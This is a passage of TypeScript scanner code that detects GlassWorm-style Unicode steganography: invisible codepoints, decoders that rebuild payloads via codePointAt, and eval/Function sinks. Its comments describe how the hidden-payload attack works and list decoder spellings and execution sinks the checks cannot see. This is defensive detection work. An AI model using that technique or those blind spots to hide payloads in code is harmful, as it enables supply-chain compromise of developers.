      //   - Bidi overrides: U+202A-202E (E2 80 AA-AE), U+2066-2069 (E2 81 A6-A9)

      // Skip ML training corpora and datasets entirely. These directories
      // intentionally contain adversarial Unicode (the model learns to
      // detect it); firing stego findings on training data teaches the
      // wrong signal and blocks legitimate ML repos.
      if (isCorpusPath(relativePath)) {
        continue;
      }

      // Skip variation selector checks for documentation files where emoji are
      // decorative, not steganographic. The isEmojiVariationSelector heuristic
      // can't cover all valid emoji bases across Unicode versions, and FE0F in
      // docs is essentially always an emoji presentation selector.
      const isDocFile = /\.(md|txt)$/i.test(relativePath) ||
        /^(README|CHANGELOG|CONTRIBUTING|AGENTS|CLAUDE|LICENSE|AUTHORS|HISTORY)/i.test(path.basename(relativePath));

      let hasVariationSelectors = false;
      let variationSelectorLine = 1;
      // A presentation selector after an emoji that only the Extended_Pictographic
      // test recognises. UNICODE-STEGO-001 does not report it, but a decoder in
      // the same file can still read the FE0E/FE0F choice after each emoji as a
      // bit, so it stays a payload for UNICODE-STEGO-002.
      let hasEmojiPresentationSelectors = false;
      let hasTagCharsIn001 = false;
      let tagCharLine001 = 1;
      let hasZeroWidth = false;
      let zeroWidthLine = 1;
      let hasMidFileBom = false;
      let midFileBomLine = 1;
      let hasBidiOverride = false;
      let bidiOverrideLine = 1;
      // The first reported code point and the offset of its line, for the Fix.
      let firstHitOffset = -1;
      let firstHitLineStart = 0;

      let currentLine = 1;
      let lineStart = 0;
      for (let i = 0; i < rawBuffer.length; i++) {
        if (rawBuffer[i] === 0x0A) {
          currentLine++;
          lineStart = i + 1;
          continue;
        }
        // Variation selectors: EF B8 80-8F (U+FE00-FE0F)
        // Skip entirely for doc files (variation selectors in markdown/changelogs
        // are virtually always emoji presentation selectors, not steganography).
        // For source files, check if preceded by a known emoji base character.
        if (
          !isDocFile &&
          rawBuffer[i] === 0xEF &&
          i + 2 < rawBuffer.length &&
          rawBuffer[i + 1] === 0xB8 &&
          rawBuffer[i + 2] >= 0x80 &&
          rawBuffer[i + 2] <= 0x8F
        ) {
          const selector = rawBuffer[i + 2];
          // FE0F after a keycap digit, a Misc Symbols/Dingbats/Misc Technical
          // symbol or an SMP emoji: a legitimate emoji presentation selector.
          if (selector === 0x8F && isEmojiVariationSelector(rawBuffer, i)) {
            // Legitimate emoji — skip
          } else if (
            // FE0E or FE0F after any other Extended_Pictographic codepoint
            // (U+2B50 U+FE0F star, U+00A9 U+FE0E copyright): not an invisible
            // codepoint for UNICODE-STEGO-001, still a payload for UNICODE-STEGO-002.
            (selector === 0x8E || selector === 0x8F) &&
            followsExtendedPictographic(rawBuffer, i)
          ) {
            hasEmojiPresentationSelectors = true;
          } else if (!hasVariationSelectors) {
            hasVariationSelectors = true;
            variationSelectorLine = currentLine;
            if (firstHitOffset < 0) {
              firstHitOffset = i;
              firstHitLineStart = lineStart;
            }
          }
        }
        // Supplementary variation selectors and unassigned code points in
        // U+E0100-E01FF: F3 A0 84 80 through F3 A0 87 BF
        if (
          rawBuffer[i] === 0xF3 &&
          i + 2 < rawBuffer.length &&
          rawBuffer[i + 1] === 0xA0 &&
          rawBuffer[i + 2] >= 0x84 &&
          rawBuffer[i + 2] <= 0x87
        ) {
          if (!hasTagCharsIn001) {
            hasTagCharsIn001 = true;
            tagCharLine001 = currentLine;
            if (firstHitOffset < 0) {
              firstHitOffset = i;
              firstHitLineStart = lineStart;
            }
          }
        }
        // Zero-width chars: U+200B/200C/200D = E2 80 8B/8C/8D
        if (
          rawBuffer[i] === 0xE2 &&
          i + 2 < rawBuffer.length &&
          rawBuffer[i + 1] === 0x80 &&
          rawBuffer[i + 2] >= 0x8B &&
          rawBuffer[i + 2] <= 0x8D &&
          // A ZWJ joining two emoji (U+1F9D1 U+200D U+1F680) is emoji construction
          !(rawBuffer[i + 2] === 0x8D && isEmojiZeroWidthJoiner(rawBuffer, i))
        ) {
          if (!hasZeroWidth) {
            hasZeroWidth = true;
            zeroWidthLine = currentLine;
            if (firstHitOffset < 0) {
              firstHitOffset = i;
              firstHitLineStart = lineStart;
            }
          }
        }
        // Mid-file BOM: U+FEFF = EF BB BF (skip if at offset 0)
        if (
          i > 0 &&
          rawBuffer[i] === 0xEF &&
          i + 2 < rawBuffer.length &&
          rawBuffer[i + 1] === 0xBB &&
          rawBuffer[i + 2] === 0xBF
        ) {
          if (!hasMidFileBom) {
            hasMidFileBom = true;
            midFileBomLine = currentLine;
            if (firstHitOffset < 0) {
              firstHitOffset = i;
              firstHitLineStart = lineStart;
            }
          }
        }
        // Bidi overrides: U+202A-202E = E2 80 AA-AE
        if (
          rawBuffer[i] === 0xE2 &&
          i + 2 < rawBuffer.length &&
          rawBuffer[i + 1] === 0x80 &&
          rawBuffer[i + 2] >= 0xAA &&
          rawBuffer[i + 2] <= 0xAE
        ) {
          if (!hasBidiOverride) {
            hasBidiOverride = true;
            bidiOverrideLine = currentLine;
            if (firstHitOffset < 0) {
              firstHitOffset = i;
              firstHitLineStart = lineStart;
            }
          }
        }
        // Bidi isolates: U+2066-2069 = E2 81 A6-A9
        if (
          rawBuffer[i] === 0xE2 &&
          i + 2 < rawBuffer.length &&
          rawBuffer[i + 1] === 0x81 &&
          rawBuffer[i + 2] >= 0xA6 &&
          rawBuffer[i + 2] <= 0xA9
        ) {
          if (!hasBidiOverride) {
            hasBidiOverride = true;
            bidiOverrideLine = currentLine;
            if (firstHitOffset < 0) {
              firstHitOffset = i;
              firstHitLineStart = lineStart;
            }
          }
        }
      }

      // #447: a minified bundle's Unicode regex table (XRegExp in Django) holds
      // these code points as range endpoints. They are data, not a payload,
      // so neither UNICODE-STEGO-001 nor UNICODE-STEGO-004 reports them, and
      // they do not corroborate UNICODE-STEGO-002.
      const isUnicodeClassData =
        (hasVariationSelectors || hasTagCharsIn001 || hasZeroWidth || hasMidFileBom ||
          hasBidiOverride || hasEmojiPresentationSelectors || rawBuffer.includes(PLANE_14_LEAD)) &&
        isMinifiedUnicodeClassData(relativePath, rawBuffer.toString('utf-8'));
      if (isUnicodeClassData) {
        hasVariationSelectors = false;
        hasEmojiPresentationSelectors = false;
        hasTagCharsIn001 = false;
        hasZeroWidth = false;
        hasMidFileBom = false;
        hasBidiOverride = false;
      }

      // Bidi and variation/tag chars are critical; zero-width-only is high
      const hasCriticalInvisible = hasVariationSelectors || hasTagCharsIn001 || hasBidiOverride;
      const hasAnyInvisible = hasCriticalInvisible || hasZeroWidth || hasMidFileBom;

      if (hasAnyInvisible) {
        const detectedTypes: string[] = [];
        if (hasVariationSelectors) detectedTypes.push('variation selectors (U+FE00-FE0F)');
        // #959 — U+E0100-E01EF is the Variation Selectors Supplement and
        // U+E01F0-E01FF is unassigned; neither is the Tags block (U+E0000-E007F).
        if (hasTagCharsIn001) detectedTypes.push('supplementary variation selectors or unassigned code points (U+E0100-E01FF)');
        if (hasZeroWidth) detectedTypes.push('zero-width characters (U+200B-200D)');
        if (hasMidFileBom) detectedTypes.push('mid-file BOM (U+FEFF)');
        if (hasBidiOverride) detectedTypes.push('bidi overrides (U+202A-202E, U+2066-2069)');

        // Determine first line hit for reporting
        const firstLine = Math.min(
          ...[
            hasVariationSelectors ? variationSelectorLine : Infinity,
            hasTagCharsIn001 ? tagCharLine001 : Infinity,
            hasZeroWidth ? zeroWidthLine : Infinity,
            hasMidFileBom ? midFileBomLine : Infinity,
            hasBidiOverride ? bidiOverrideLine : Infinity,
          ]
        );

        // The Fix escapes the first reported code point when it sits inside a
        // string literal, and deletes it otherwise. Comments are blanked first
        // (block state carried from the top of the file), so one in a comment
        // is deleted; a line too long to lex safely is read as code.
        const firstHitCodePoint =
          rawBuffer.subarray(firstHitOffset, firstHitOffset + 4).toString('utf-8').codePointAt(0) ?? 0;
        const lineEnd = rawBuffer.indexOf(0x0A, firstHitOffset);
        const firstHitLineText = rawBuffer
          .subarray(firstHitLineStart, lineEnd < 0 ? rawBuffer.length : lineEnd)
          .toString('utf-8');
        const firstHitColumn = rawBuffer.subarray(firstHitLineStart, firstHitOffset).toString('utf-8').length;
        let firstHitInsideString = false;
        if (firstHitLineText.length <= MAX_LINE_LENGTH) {
          const commentState = { inBlockComment: false };
          const before = rawBuffer.subarray(0, firstHitLineStart).toString('utf-8').split('\n');
          before.pop(); // the empty tail after the newline that ends the previous line
          for (const prior of before) {
            if (prior.length <= MAX_LINE_LENGTH) blankCommentRegions(prior, commentState);
          }
          firstHitInsideString = isMatchInsideStringLiteral(
            blankCommentRegions(firstHitLineText, commentState),
            firstHitColumn,
          );
        }

        // The clause the message and the guidance share, so the two channels
        // name the same types in the same words.
        const found = `Found ${detectedTypes.join(' and ')}`;

        findings.push({
          checkId: 'UNICODE-STEGO-001',
          name: 'Invisible Unicode Codepoints Detected',
          description: 'Source file contains invisible Unicode codepoints that can hide malicious payloads (GlassWorm attack vector)',
          category: 'unicode-stego',
          severity: hasCriticalInvisible ? 'critical' : 'high',
          passed: false,
          message: `${found} in ${relativePath}`,
          file: relativePath,
          line: firstLine,
          fixable: false,
          fix: invisibleCodepointFix(relativePath, firstHitCodePoint, firstLine, firstHitInsideString),
          // #959 — the text channel renders `guidance`, not `message`, so the
          // guidance opens with the message's own `Found <types>` clause or
          // the default output never says which invisible characters were
          // found. The path stays out of it: the header line above the
          // guidance already prints it, escaped.
          guidance: `${found}. Invisible Unicode codepoints can hide malicious payloads in source code. This is the GlassWorm attack vector. Replace any that a string literal needs with its escape sequence, and delete the rest.`,
        });
      }

      // UNICODE-STEGO-002: GlassWorm Decoder Pattern
      // Detect .codePointAt( combined with an integer literal whose value lies in
      // the variation selector or tag range, in any spelling (hasStegoRangeLiteral)
      const content = rawBuffer.toString('utf-8');
      const lines = content.split('\n');
      let hasCodePointAt = false;
      let hasRangeLiteral = false;
      let codePointAtLine = 0;
      let rangeLiteralLine = 0;

      // #475, the execution-sink corroborator. BOTH PATTERNS ARE THE ONES THIS
      // CHECK HAS ALWAYS USED, character for character. What moved is the text
      // they are asked about, and only in the two directions the issue names:
      //
      //  1. THE SAME LINE POPULATION AS THE PRESENCE LOOP. The two signals below
      //     skip a line over MAX_LINE_LENGTH; the corroborator used to run over
      //     whole file content, so an `eval(` inside a minified bundle line
      //     corroborated `.codePointAt(` and a range literal read from ordinary
      //     lines the bundle had nothing to do with. One loop now reads one
      //     population, so the two cannot disagree about which lines exist.
      //  2. COMMENTS AND STRING LITERALS ARE NOT CODE. `src/hardening/scanner.ts`
      //     self-flagged CRITICAL on the `eval(...)` in a doc comment and the
      //     `'eval() dynamic execution'` label of a detection rule, and stayed
      //     out of its own score only because `.hmaignore` excludes the path.
      //     Comments are blanked by `blankCommentRegions` (block state carried
      //     across lines); strings are left to `isMatchInsideStringLiteral`, the
      //     predicate NEMO-009 already uses for the same question one line at a
      //     time.
      //
      // WHAT THIS IS NOT: the sink VOCABULARY is unchanged and deliberately so.
      // `vm.runInNewContext`, `globalThis.eval`, `(0,eval)`, a constructor chain,
      // `Reflect.construct`, dynamic `import()`, `child_process` and
      // `module._compile` still do not corroborate. Widening the regex is a
      // semantic question answered by a lexical test for the third time; it
      // belongs with #424's AST dataflow work, and the finding's own guidance
      // already tells the reader which sinks it cannot see.
      //
      // The two patterns below are per-line, and `eval` and `(` separated by
      // a NEWLINE is legal JavaScript, so the loop carries one bit of state
      // across the line boundary (HMA-31.AC3): a line whose last code token
      // (outside strings and comments) is `eval`, `Function` or
      // `new Function`, followed by the next line with any code on it opening
      // with `(`, is the same call the same-line patterns match, and it
      // corroborates. The patterns themselves stay byte-identical — the
      // newline case is state, not vocabulary.
      const EXECUTION_SINK_PATTERNS = [
        /(?:^|[^\w.$])eval\s*\(/,
        /(?:^|[^\w.$])(?:new\s+)?Function\s*\(/,
      ];
      // Scanned with `g` so a line can be walked past a mention and still reach a
      // real call after it — `const label = 'eval() docs'; eval(payload);` has
      // both, and a first-match-only reader would answer for the label and stop.
      // Built from `.source`, so the patterns above stay the literal bytes this
      // check has always carried and a reader can diff them without reading here.
      // `^` still anchors to index 0 only (no `m`), which is what makes the
      // second and later matches on a line require the `[^\w.$]` arm.
      const executionSinkScanners = EXECUTION_SINK_PATTERNS.map(
        (pattern) => new RegExp(pattern.source, 'g'),
      );
      const sinkCommentState = { inBlockComment: false };
      let hasExecutionSink = false;
      // HMA-31.AC3: the cross-line half of the sink patterns above. The same
      // two sinks with the same `[^\w.$]` guard against `foo.eval`, anchored
      // to end of line instead of to `(`; no new sink vocabulary.
      const TRAILING_SINK_TOKEN = /(?:^|[^\w.$])((?:new\s+)?Function|eval)\s*$/;
      let pendingSinkToken = false;
      // HMA-31.AC4: a line over MAX_LINE_LENGTH is still skipped whole — the
      // bound is what keeps a minified bundle from corroborating signals read
      // from ordinary lines — but when such a line carries a sink token by a
      // plain substring test, the uncorroborated message names it below, so
      // the reader learns the line was not read rather than read and cleared.
      let skippedSinkLine = 0;

      for (let i = 0; i < lines.length; i++) {
        const line = lines[i];
        if (line.length > MAX_LINE_LENGTH) {
          if (
            skippedSinkLine === 0 &&
            (line.includes('eval(') || line.includes('Function('))
          ) {
            skippedSinkLine = i + 1;
          }
          // A skipped line is not blank: whatever follows it is not the
          // continuation of a trailing sink token above it, so the carry
          // ends here rather than leaking across the unread line.
          pendingSinkToken = false;
          continue;
        }
        if (!hasCodePointAt && line.includes('.codePointAt(')) {
          hasCodePointAt = true;
          codePointAtLine = i + 1;
        }
        if (!hasRangeLiteral && hasStegoRangeLiteral(line)) {
          hasRangeLiteral = true;
          rangeLiteralLine = i + 1;
        }
        // A line that carries neither sink token, cannot open or close a
        // block comment, and has no pending cross-line sink token leaves both
        // the state and the answer unchanged, so the character walk is
        // skipped rather than run over every line of every scanned file.
        // `inBlockComment` forces the walk because only the walk can find the
        // closing delimiter; `pendingSinkToken` forces it because only the
        // blanked line says whether its first code character is `(`.
        const mayAffectSink =
          !hasExecutionSink &&
          (pendingSinkToken ||
            sinkCommentState.inBlockComment ||
            line.includes('/*') ||
            line.includes('*/') ||
            line.includes('eval') ||
            line.includes('Function'));
        if (!mayAffectSink) continue;
        const codeLine = blankCommentRegions(line, sinkCommentState);
        if (pendingSinkToken) {
          const firstCode = codeLine.trimStart();
          if (firstCode.length > 0) {
            // A blank or comment-only line does not consume the pending
            // token, same as the whitespace `\s*` inside the per-line
            // patterns; the first line with code either opens the call or
            // ends the carry.
            pendingSinkToken = false;
            if (firstCode.startsWith('(')) {
              hasExecutionSink = true;
            }
          }
        }
        for (const sinkScanner of executionSinkScanners) {
          sinkScanner.lastIndex = 0;
          let m: RegExpExecArray | null;
          while ((m = sinkScanner.exec(codeLine)) !== null) {
            // The patterns open with `(?:^|[^\w.$])`, so `m.index` is the
            // character BEFORE the token — and when that character is the
            // opening quote of a string, asking the predicate about it answers
            // for a position that is not yet inside the string. Ask about the
            // token.
            const tokenOffset = m[0].search(/eval|Function/);
            const tokenIndex = m.index + (tokenOffset >= 0 ? tokenOffset : 0);
            if (!isMatchInsideStringLiteral(codeLine, tokenIndex)) {
              hasExecutionSink = true;
              break;
            }
            // A zero-length match cannot happen here (both patterns require a
            // token and a paren), but advancing explicitly keeps the loop
            // terminating on any future edit to them.
            if (sinkScanner.lastIndex <= m.index) sinkScanner.lastIndex = m.index + 1;
          }
          if (hasExecutionSink) break;
        }
        if (!hasExecutionSink) {
          const trailing = TRAILING_SINK_TOKEN.exec(codeLine);
          if (trailing) {
            // Same discipline as the per-line loop above: the token must be
            // code, not a string mention. Ask the predicate about the token
            // itself, not the guard character before it.
            const tokenIndex = trailing.index + trailing[0].indexOf(trailing[1]);
            if (!isMatchInsideStringLiteral(codeLine, tokenIndex)) {
              pendingSinkToken = true;
            }
          }
        }
      }

      // This check used to consult a regex over the file PATH
      // (`/analyz|detect|scan|check|inspect|enhanc|stego/i`), which this file's own
      // comment called an attacker-controllable weak signal. Measured consequences:
      // precision 0/7 on real-world code, and our own stego analyzer was held clean
      // only by its filename, so copying it to another name self-flagged. The path is
      // no longer consulted BY THIS CHECK, so no filename can make it skip a file.
      //
      // It does NOT follow that a rename can no longer change a verdict, and an earlier
      // draft of this comment claimed exactly that. The `hasAnyInvisible` corroborator
      // below is UNICODE-STEGO-001's result, and that check is gated on `isDocFile`,
      // which DOES read the path: it skips variation selectors in `.md`/`.txt` and in
      // files whose basename begins README/CHANGELOG/CONTRIBUTING/AGENTS/CLAUDE/LICENSE/
      // AUTHORS/HISTORY. So a decoder corroborated ONLY by an embedded payload is MEDIUM
      // under one of those names and CRITICAL under another. Measured on byte-identical
      // content: `payload-carrier.js` exits 1, `README-carrier.js` exits 0. A decoder
      // corroborated by a recognised execution sink is CRITICAL under every name. That
      // asymmetry predates this change, is disclosed in the release notes, and is not
      // fixed here.
      //
      // Reconstitution — String.fromCodePoint/fromCharCode, the decoder half of
      // GlassWorm — is EVIDENCE ABOUT THE FILE, not a gate on the finding. It was a
      // required conjunct for one commit and that was wrong: a required conjunct on
      // one SPELLING is a rule about that spelling, not about the class. Measured
      // against the previous release, requiring it dropped 10 working decoder
      // spellings to no finding at all — `.map(String.fromCodePoint)`,
      // `Array.from(out, ...)`, an alias, a destructured `{ fromCharCode }`,
      // `String['fromCodePoint']`, `Reflect.apply`, `Buffer.from(out).toString()`,
      // `new TextDecoder().decode()`, a `JSON.parse('"\\uXXXX"')` round trip and an
      // indexed alphabet table — every one of which reconstituted a tag-range payload
      // and passed it to a sink. Each is pinned by a test in unicode-stego.test.ts.
      // The attacker picks the spelling, so the spelling cannot be the gate. What the
      // signal is good for is describing the file accurately, so it selects the
      // wording below and nothing else. Narrowing on semantics rather than spelling
      // needs dataflow, which is #424's AST analyzer, not another regex.
      const hasStringReconstitution = /String\.from(?:CodePoint|CharCode)\s*\(/.test(content);

      // Severity. A decoder pattern is evidence of CAPABILITY, not of malice, so on
      // its own it is a lead to follow rather than a stop-the-line finding. Critical
      // requires corroboration, and both corroborators are read from THIS file so a
      // finding's severity never depends on the order the tree is walked in:
      //   1. an execution sink here, so a decoded string can reach eval/Function;
      //   2. a variation-selector or tag-character payload here — the invisible
      //      classes this decoder shape actually reconstitutes (its range is
      //      FE0x / E01xx). A lone zero-width char or a mid-file BOM is NOT such a
      //      payload: a single U+200B is not a decodable string, and one common
      //      benign use is escaping a comment delimiter (a `**/` inside a JSDoc),
      //      so corroborating on it grades a legitimate escape as the attack and
      //      fires hardest on the people doing the right thing (#475). UNICODE-
      //      STEGO-001 still reports the zero-width char on its own (a HIGH lead);
      //      it just does not lift THIS decoder finding to CRITICAL.
      // Neither corroborator holds for a test that builds a payload and asserts a
      // sanitiser escapes it — a correct DEFENCE against this technique.
      //
      // `hasExecutionSink` is settled in the presence loop above, over the same
      // lines and with comments and string literals excluded — see the block
      // there for what did and did not change about it.
      const hasDecodablePayload =
        hasVariationSelectors || hasTagCharsIn001 || hasEmojiPresentationSelectors;
      const corroborated = hasExecutionSink || hasDecodablePayload;

      if (hasCodePointAt && hasRangeLiteral) {
        // Report the EARLIER of the two signals. Reporting the first `.codePointAt(`
        // sent readers to the wrong line whenever the range literal that actually
        // discriminates the finding sat above it.
        const reportedLine = Math.min(codePointAtLine, rangeLiteralLine);
        const corroboration = hasExecutionSink
          ? 'an execution sink (eval/Function) in the same file'
          : hasVariationSelectors || hasTagCharsIn001
            ? 'a variation-selector or tag-character payload in the same file (UNICODE-STEGO-001)'
            : hasDecodablePayload
              ? 'a presentation selector after an emoji in the same file, which this decoder shape reads as a bit'
              : null;
        // Say what was actually observed. A file that only READS codepoints must not
        // be described as reconstituting them; that sentence would be false about the
        // file, and a reader who checks it would find the check lying about evidence.
        const act = hasStringReconstitution
          ? 'reconstitutes strings from'
          : 'reads';

        findings.push({
          checkId: 'UNICODE-STEGO-002',
          name: 'GlassWorm Decoder Pattern Detected',
          description: corroboration
            ? `Source file ${act} Unicode variation selector or tag character codepoints AND carries corroborating evidence - this is the decoder half of a GlassWorm attack`
            : `Source file ${act} Unicode variation selector or tag character codepoints. This is the shape of a GlassWorm decoder, but neither corroborator this check recognises is present - no literal eval( or Function( call in code, and no variation-selector or tag-character payload`,
          category: 'unicode-stego',
          severity: corroborated ? 'critical' : 'medium',
          passed: false,
          message: corroboration
            ? `Found GlassWorm decoder pattern in ${relativePath} (codepoint range literal at line ${rangeLiteralLine}, .codePointAt at line ${codePointAtLine}), corroborated by ${corroboration}`
            : `Found GlassWorm decoder shape in ${relativePath} (codepoint range literal at line ${rangeLiteralLine}, .codePointAt at line ${codePointAtLine}), uncorroborated${
                skippedSinkLine > 0
                  ? ` — note: line ${skippedSinkLine} contains an eval( or Function( token but was not read, because it exceeds the ${MAX_LINE_LENGTH}-character per-line limit`
                  : ''
              }`,
          file: relativePath,
          line: reportedLine,
          fixable: false,
          fix: corroboration
            ? `sed -n '${Math.max(1, reportedLine - 5)},${reportedLine + 20}p' ${shellEscape(relativePath)}   # trace this codepoint range to whatever consumes it, then remove the decoder`
            : `sed -n '${Math.max(1, reportedLine - 5)},${reportedLine + 20}p' ${shellEscape(relativePath)}   # confirm this decodes for inspection, not for execution`,
          guidance: corroboration
            ? `The GlassWorm attack hides a payload in invisible Unicode characters and rebuilds it at runtime from their codepoints. This file ${act} those codepoints AND carries corroborating evidence, so treat it as live until traced. Follow the value from the range literal to whatever consumes it.`
            : `This file ${act} codepoints in the variation selector or tag range. Sanitisers, linters, width calculators and tests for this attack all legitimately do the same thing, which is why this is a lead rather than a verdict. What was actually checked, stated narrowly on purpose: no literal eval( or Function( call appears in this file's CODE - one written inside a comment or a string literal is a mention rather than a call site and is not counted, and a line longer than the scanner's per-line limit is not read here any more than it is by the two signals this finding is built from - and no variation-selector or tag-character payload - the invisible classes this shape decodes - is present (a lone zero-width char or a mid-file BOM, which UNICODE-STEGO-001 may still report on its own, does not corroborate this finding). Neither is a statement about the class. A decoded string can reach an executor through vm, child_process, a dynamic import(), a member expression such as globalThis.eval, or the Function constructor reached through a prototype chain, and this check recognises none of those - so read the file rather than trusting this line. Reconstitution likewise has many spellings (an alias, a destructured binding, .map, Buffer.from, TextDecoder), so its absence from the message above is not proof the file does not rebuild a string.`,
        });
      }

      // UNICODE-STEGO-003: Eval on Empty String
      // Find eval() or Function() calls where the string argument has few visible chars but many bytes
      // quotedCallMatches yields this pattern's global matches, skipping the
      // calls whose quote is never closed instead of running the lazy body to
      // the end of the file from each of them.
      const evalPattern = /(?:eval|Function)\s*\(\s*(['"`])([\s\S]*?)\1\s*\)/y;
      for (const evalMatch of quotedCallMatches(content, evalPattern)) {
        const matchedStr = evalMatch[2];
        // Count truly visible characters by excluding invisible Unicode ranges:
        // - Control characters (U+0000-001F, U+007F-009F)
        // - Variation selectors (U+FE00-FE0F)
        // - Zero-width characters (U+200B-200F, U+2060, U+FEFF)
        // - Plane-14 invisibles (U+E0000-EFFFF), the range UNICODE-STEGO-004
        //   reports: the Tags block U+E0000-E007F, the Variation Selectors
        //   Supplement U+E0100-E01EF and the unassigned U+E0080-E00FF (#959)
        //   and U+E01F0-EFFFF (#959, #999)
        // - Combining marks and other invisible codepoints
        let visibleChars = 0;
        for (const ch of matchedStr) {
          const cp = ch.codePointAt(0)!;
          if (cp <= 0x1F) continue; // C0 controls
          if (cp >= 0x7F && cp <= 0x9F) continue; // C1 controls
          if (cp >= 0x200B && cp <= 0x200F) continue; // zero-width chars
          if (cp === 0x2060 || cp === 0xFEFF) continue; // word joiner, BOM
          if (cp >= 0xFE00 && cp <= 0xFE0F) continue; // variation selectors
          if (cp >= 0xE0000 && cp <= 0xEFFFF) continue; // plane 14: Tags block, variation selector supplement, unassigned
          visibleChars++;
        }
        const byteLength = Buffer.byteLength(matchedStr, 'utf-8');

        if (visibleChars < 5 && byteLength > 100) {
          // Find the line number
          const offset = evalMatch.index;
          let evalLine = 1;
          for (let j = 0; j < offset && j < content.length; j++) {
            if (content[j] === '\n') evalLine++;
          }

          findings.push({
            checkId: 'UNICODE-STEGO-003',
            name: 'Eval on String with Hidden Payload',
            description: 'eval() or Function() is called with a string that has very few visible characters but a large byte footprint - indicates invisible Unicode payload',
            category: 'unicode-stego',
            severity: 'critical',
            passed: false,
            message: `Found eval/Function with ${visibleChars} visible chars but ${byteLength} bytes in ${relativePath}`,
            file: relativePath,
            line: evalLine,
            fixable: false,
            fix: commandNaming(relativePath, (q) => `node -e ${shellEscape(STEGO_CODEPOINT_LISTER)} ${q}`)
              ?? 'List the code points above U+0200 in the file named in this finding with a hex editor. Its name contains characters that cannot be shown truthfully in a shell command, so no runnable citation is offered.',
            guidance: 'eval() or Function() called with mostly invisible characters is a strong indicator of a GlassWorm payload. The string contains hidden Unicode characters encoding malicious code. Remove the eval/Function call and audit the file.',
          });
          break; // One finding per file
        }
      }

      // UNICODE-STEGO-004: Tag Character Block Presence
      // Scan for any plane-14 character, U+E0000-U+EFFFF (broader than 001:
      // adds the Tags block U+E0000-E007F and the unassigned U+E0080-E00FF and
      // U+E0200-EFFFF, #999)
      // UTF-8 encoding: F3 A0 80 80 through F3 AF BF BF
      let hasTagBlock = false;
      let tagBlockLine = 1;
      currentLine = 1;

      for (let i = 0; i < rawBuffer.length; i++) {
        if (rawBuffer[i] === 0x0A) {
          currentLine++;
          continue;
        }
        if (
          rawBuffer[i] === 0xF3 &&
          i + 3 < rawBuffer.length &&
          rawBuffer[i + 1] >= 0xA0 &&
          rawBuffer[i + 1] <= 0xAF &&
          rawBuffer[i + 2] >= 0x80 &&
          rawBuffer[i + 2] <= 0xBF
        ) {
          hasTagBlock = true;
          tagBlockLine = currentLine;
          break;
        }
      }

      if (hasTagBlock && !isUnicodeClassData) {
        // Only add UNICODE-STEGO-004 if we did not already flag tag chars in 001
        // (004 is broader - covers U+E0000-U+EFFFF, 001 only covers U+E0100-E01FF)
        const already001 = findings.some(
          (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === relativePath
        );
        if (!already001) {
          findings.push({
            checkId: 'UNICODE-STEGO-004',
            name: 'Invisible Plane-14 Characters Detected',
            description: 'Source file contains Unicode Tags block, Variation Selectors Supplement or unassigned plane-14 characters (U+E0000-U+EFFFF), which have no visible rendering and can be used to hide data',
            category: 'unicode-stego',
            severity: 'high',
            passed: false,
            message: `Found invisible plane-14 characters (U+E0000-U+EFFFF) in ${relativePath}`,
            file: relativePath,
            line: tagBlockLine,
            fixable: false,
            fix: stegoPlane14Fix(relativePath),
            guidance: 'Unicode Tags block, Variation Selectors Supplement and unassigned plane-14 characters (U+E0000-U+EFFFF) are invisible and have no legitimate use in source code. They can encode hidden data or malicious payloads. Remove all of these characters.',
          });
        }
      }

      // UNICODE-STEGO-005: Homoglyph Confusable Detection
      // Detect Cyrillic/Greek characters that look identical to Latin but have different codepoints.
      // These can be used to bypass code review and hide malicious identifiers.
      const homoglyphCodepoints = new Set([
        // Cyrillic uppercase that look like Latin: A, B, C, E, H, K, M, O, P, T, X
        0x0410, 0x0412, 0x0421, 0x0415, 0x041D, 0x041A, 0x041C, 0x041E, 0x0420, 0x0422, 0x0425,
        // Cyrillic lowercase that look like Latin: a, e, o, p, c, x
        0x0430, 0x0435, 0x043E, 0x0440, 0x0441, 0x0445,
        // Fullwidth Latin (U+FF21-FF3A, U+FF41-FF5A) -- spot-check common ones
        0xFF21, 0xFF22, 0xFF41, 0xFF42,
      ]);

      let homoglyphFound = false;
      let homoglyphLine = 1;
      let homoglyphChar = '';
      const contentForHomoglyph = content || rawBuffer.toString('utf-8');
      const homoglyphLines = contentForHomoglyph.split('\n');

      // Track markdown code fences: homoglyphs inside ```...``` blocks in .md files
      // are documentation examples, not executable code — skip them.
      const isMarkdown = relativePath.endsWith('.md') || relativePath.endsWith('.txt');
      let inCodeFence = false;

      // #468: a homoglyph detector has to carry the codepoints it detects, so
      // this check fired HIGH on our own stego analyzer and on any confusables
      // table. Two readings narrow it to the attack:
      //  1. COMMENTS ARE NOT CODE. The whole-line skip below missed a trailing
      //     comment (`0x0430, // <letter> (a)`) and a block comment line with no
      //     `*` prefix. Where `//` and `/* */` are comment syntax, each line is
      //     blanked by `blankCommentRegions` (block state carried across lines),
      //     the masker STEGO-002 uses. Elsewhere `//` is not a comment
      //     (`https://` in prose or YAML), so the line is read as written.
      //  2. A TABLE ENTRY IS NOT A USE. A confusable is reported when it is
      //     mixed into a Latin word (a directly adjacent ASCII letter or digit,
      //     inside a string or not) or forms an identifier outside string
      //     literals. One standing alone inside a string is a declaration.
      const blanksJsComments = /\.(?:ts|tsx|js|jsx|mjs|cjs)$/i.test(relativePath);
      const homoglyphCommentState = { inBlockComment: false };
      const ASCII_ALNUM = /[A-Za-z0-9]/;

      for (let lineIdx = 0; lineIdx < homoglyphLines.length; lineIdx++) {
        const line = homoglyphLines[lineIdx];
        if (line.length > MAX_LINE_LENGTH) {
          // The unread line may have closed a block comment. Reading what
          // follows as code can only report more, never less.
          homoglyphCommentState.inBlockComment = false;
          continue;
        }

        // Track code fence boundaries in markdown files
        if (isMarkdown && line.trimStart().startsWith('```')) {
          inCodeFence = !inCodeFence;
          continue;
        }
        // Skip lines inside markdown code fences (documentation examples)
        if (isMarkdown && inCodeFence) continue;

        // Blanked before the skip below, so a ` */` line the skip drops still
        // closes its block. A line with no `/` outside a block has no comment.
        const codeLine =
          blanksJsComments && (homoglyphCommentState.inBlockComment || line.includes('/'))
            ? blankCommentRegions(line, homoglyphCommentState)
            : line;

        // Skip comment lines
        const trimmed = line.trimStart();
        if (trimmed.startsWith('//') || trimmed.startsWith('#') || trimmed.startsWith('*')) continue;

        const chars = [...codeLine];
        // `unitIndex` is the UTF-16 offset of `chars[ci]`, the index the
        // string-literal predicate reads.
        for (let ci = 0, unitIndex = 0; ci < chars.length; unitIndex += chars[ci].length, ci++) {
          const cp = chars[ci].codePointAt(0)!;
          if (homoglyphCodepoints.has(cp)) {
